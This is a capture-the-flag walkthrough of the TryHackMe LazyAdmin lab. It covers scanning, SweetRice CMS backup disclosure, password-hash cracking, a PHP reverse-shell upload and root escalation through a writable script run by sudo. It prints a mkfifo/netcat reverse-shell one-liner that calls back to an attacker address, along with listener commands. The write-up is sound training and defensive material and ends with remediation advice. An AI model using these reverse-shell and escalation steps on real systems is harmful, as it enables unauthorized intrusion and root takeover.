# LazyAdmin — TryHackMe Walkthrough

A walkthrough of the **LazyAdmin** room on TryHackMe, covering network reconnaissance, web directory enumeration, discovery of a SweetRice CMS installation, and exploitation of exposed backup functionality to recover a MySQL database backup. The recovered database hash is cracked to obtain application credentials, which are then used to access the SweetRice administrator dashboard. An authenticated file-upload feature provides an initial reverse shell as `www-data`. Local enumeration reveals a writable script invoked by a privileged Perl backup script, allowing the script to be replaced with a reverse-shell command and executed through sudo to obtain root access.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, hashes, callback addresses, and flags are lab-specific. Recovered secrets are omitted from this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | LazyAdmin |
| Difficulty | Easy |
| Operating System | Linux — Ubuntu (Apache/Ubuntu service fingerprint; exact release not confirmed in the report) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Application | SweetRice CMS |
| Main Vulnerabilities | Exposed SweetRice backup, weak/recoverable CMS credentials, authenticated file upload, unsafe privileged backup script |
| Initial Access | SweetRice backup disclosure → database hash cracking → CMS login → PHP reverse shell |
| User Context | `www-data` |
| Privilege Escalation | Writable `/etc/copy.sh` invoked by `sudo perl /home/itguy/backup.pl` |
| Final Access | Root |

## Scope

The assessment covers the externally exposed SSH and HTTP services, web content discovery, SweetRice CMS backup exposure, database credential recovery, authenticated file upload, and local privilege escalation. The documented privilege-escalation path abuses a root-run Perl backup script that executes a separate shell script from `/etc`, where the web-server account can overwrite its contents.

## Objectives

- Enumerate exposed services and identify the web server.
- Discover web directories and identify the `/content/` path.
- Identify the SweetRice CMS backup exposure and retrieve the database backup.
- Extract and crack the stored administrator password hash.
- Discover the additional `/as/` administrator login path.
- Authenticate to the SweetRice dashboard.
- Upload a PHP reverse shell through the Media Center.
- Establish a shell as `www-data` and retrieve the user flag.
- Inspect `/home/itguy/backup.pl` and `/etc/copy.sh`.
- Abuse the privileged Perl script to execute a reverse shell as root.
- Retrieve `/root/root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `SweetRice CMS` · `Exploit-DB` · `MySQL` · `Hash Cracking` · `PHP` · `Netcat` · `Linux Enumeration` · `Perl` · `sudo` · `Reverse Shell`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster directory enumeration
        |
        v
Discover /content/
        |
        v
SweetRice backup disclosure (Exploit-DB 40718)
        |
        v
Retrieve MySQL database backup
        |
        v
Extract and crack administrator password hash
        |
        v
Discover /as/ login (Exploit-DB 40716)
        |
        v
SweetRice administrator access
        |
        v
Upload PHP reverse shell through Media Center
        |
        v
Reverse shell as www-data
        |
        v
Retrieve /home/itguy/user.txt
        |
        v
Inspect backup.pl and /etc/copy.sh
        |
        v
Overwrite copy.sh with reverse-shell command
        |
        v
sudo perl /home/itguy/backup.pl
        |
        v
Root shell and /root/root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan using Nmap to identify open ports, running services, and service versions.

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and HTTP on port `80`, with Apache serving the web application.

![LazyAdmin walkthrough evidence 01](assets/lazyadmin-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server for directories and files. The report uses Gobuster and discovers the `/content/` path.

```bash
gobuster dir -u http://<TARGET_IP>/ -w <WORDLIST_PATH>
```

![LazyAdmin walkthrough evidence 02](assets/lazyadmin-stage-02.png)

Browse to the discovered path:

```text
http://<TARGET_IP>/content/
```

The page identifies the site as a SweetRice CMS installation and indicates that the site is still being configured.

### 3. SweetRice Backup Disclosure

The report follows the publicly documented SweetRice backup disclosure issue:

- [Exploit-DB 40718 — SweetRice Backup Disclosure](https://www.exploit-db.com/exploits/40718)

The exposed backup functionality allows database backup files to be retrieved. The report examines the downloaded MySQL backup and identifies a stored account hash.

![LazyAdmin walkthrough evidence 03](assets/lazyadmin-stage-03.png)

### 4. Recover the CMS Password

The database backup contains a password hash. The report submits the hash to CrackStation and obtains a plaintext password. The recovered password is intentionally not repeated in this README.

![LazyAdmin walkthrough evidence 04](assets/lazyadmin-stage-04.png)

### 5. Discover the Administrator Login

The report then uses the SweetRice administrator-login discovery described by:

- [Exploit-DB 40716 — SweetRice Admin Login Discovery](https://www.exploit-db.com/exploits/40716)

This identifies the additional `/as/` path used for administrator authentication.

```text
http://<TARGET_IP>/as/
```

![LazyAdmin walkthrough evidence 05](assets/lazyadmin-stage-05.png)

### 6. Authenticate to the SweetRice Dashboard

Use the recovered database-manager username and password to authenticate to the SweetRice administration interface. The report shows successful access to the dashboard.

![LazyAdmin walkthrough evidence 06](assets/lazyadmin-stage-06.png)

### 7. Upload a PHP Reverse Shell

The SweetRice Media Center provides a file-upload feature. The report uses it to upload a PHP reverse-shell script. Configure the callback IP to the attacking machine's reachable lab/VPN address and use the same port on the listener and in the PHP payload.

The screenshot shows the Media Center upload interface and the reverse-shell file being uploaded.

![LazyAdmin walkthrough evidence 07](assets/lazyadmin-stage-07.png)

Start a Netcat listener on port `1234`:

```bash
nc -nvlp 1234
```

![LazyAdmin walkthrough evidence 08](assets/lazyadmin-stage-08.png)

Trigger the uploaded PHP file through the web server. When it executes, the listener receives a connection. Verify the shell identity:

```bash
whoami
id
```

The report confirms the initial shell is running as `www-data`.

![LazyAdmin walkthrough evidence 09](assets/lazyadmin-stage-09.png)

### 8. Retrieve the User Flag and Inspect the Home Directory

The report navigates to the `itguy` home directory and identifies `user.txt` and `backup.pl`.

```bash
cd /home/itguy
ls -la
cat user.txt
```

The user flag is recorded in the screenshot. The `backup.pl` script is important because it invokes another script at `/etc/copy.sh`.

![LazyAdmin walkthrough evidence 10](assets/lazyadmin-stage-10.png)

### 9. Inspect the Privileged Backup Script

Review the Perl backup script and the shell script it invokes:

```bash
cat /home/itguy/backup.pl
cat /etc/copy.sh
```

The report shows that `backup.pl` executes the shell script using a command equivalent to:

```perl
system("sh", "/etc/copy.sh");
```

The important security issue is that the script at `/etc/copy.sh` can be modified by the compromised web-server account, while the Perl backup script is permitted to run with elevated privileges through sudo.

![LazyAdmin walkthrough evidence 11](assets/lazyadmin-stage-11.png)

### 10. Prepare the Root Reverse Shell

The report overwrites `/etc/copy.sh` with a shell command that creates a FIFO and connects an interactive shell to a Netcat listener. Use your own reachable lab/VPN callback address and keep the port consistent.

**Reverse-shell command structure:**

```bash
rm -f /tmp/f
mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER_IP> 5554 >/tmp/f
```

The report writes the command into `/etc/copy.sh`. Ensure the shell script contains the intended command and that the file is writable in the lab context.

![LazyAdmin walkthrough evidence 12](assets/lazyadmin-stage-12.png)

### 11. Start the Listener and Execute the Backup Script

Start a second Netcat listener on port `5554`:

```bash
nc -nvlp 5554
```

Then execute the Perl backup script through the sudo permission documented in the report:

```bash
sudo perl /home/itguy/backup.pl
```

Because the privileged Perl script invokes the overwritten `/etc/copy.sh`, the callback shell is received by the listener.

![LazyAdmin walkthrough evidence 13](assets/lazyadmin-stage-13.png)

### 12. Verify Root Access and Retrieve the Root Flag

Verify the effective identity and read the root flag:

```bash
whoami
cat /root/root.txt
```

The final screenshot shows the callback shell running as `root` and the contents of `/root/root.txt`.

![LazyAdmin walkthrough evidence 14](assets/lazyadmin-stage-14.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| SweetRice backup disclosure | High | Exposes database backup data, including password hashes |
| Weak/recoverable CMS password hash | High | Enables administrator authentication after hash recovery |
| Additional administrator login path | Informational | Reveals an administrative endpoint that should not be unnecessarily exposed |
| Authenticated Media Center file upload | High | Allows an administrator account to upload executable PHP content and obtain a web shell |
| Writable `/etc/copy.sh` invoked by a privileged script | Critical | Allows a low-privileged account to influence commands executed in a privileged context |
| Sudo permission to execute `backup.pl` | Critical | Provides a route to root when the invoked script is attacker-controlled |

## Remediation Recommendations

- Upgrade SweetRice CMS to a supported, secure version and remove known vulnerable backup functionality.
- Prevent database backups and configuration files from being exposed through the web server.
- Store password hashes using a modern password-hashing algorithm with unique salts and appropriate work factors.
- Enforce strong, unique administrator passwords and multi-factor authentication where supported.
- Restrict administrator endpoints and monitor authentication attempts.
- Validate uploaded files by content and extension, store uploads outside executable web paths, and prevent server-side execution in upload directories.
- Ensure privileged scripts and every file they execute are owned by root and not writable by unprivileged users.
- Avoid invoking mutable scripts from privileged workflows.
- Restrict sudo permissions to the minimum required commands and arguments.
- Rotate credentials and review logs after any exposure.

## References

- [TryHackMe — LazyAdmin](https://tryhackme.com/room/lazyadmin)
- [Exploit-DB 40718 — SweetRice Backup Disclosure](https://www.exploit-db.com/exploits/40718)
- [Exploit-DB 40716 — SweetRice Admin Login Discovery](https://www.exploit-db.com/exploits/40716)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [CrackStation](https://crackstation.net/)

---

*All 14 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and mapped to their corresponding walkthrough stages from the original DOCX. Commands are copyable; target and callback addresses use placeholders, and recovered credentials are omitted.*
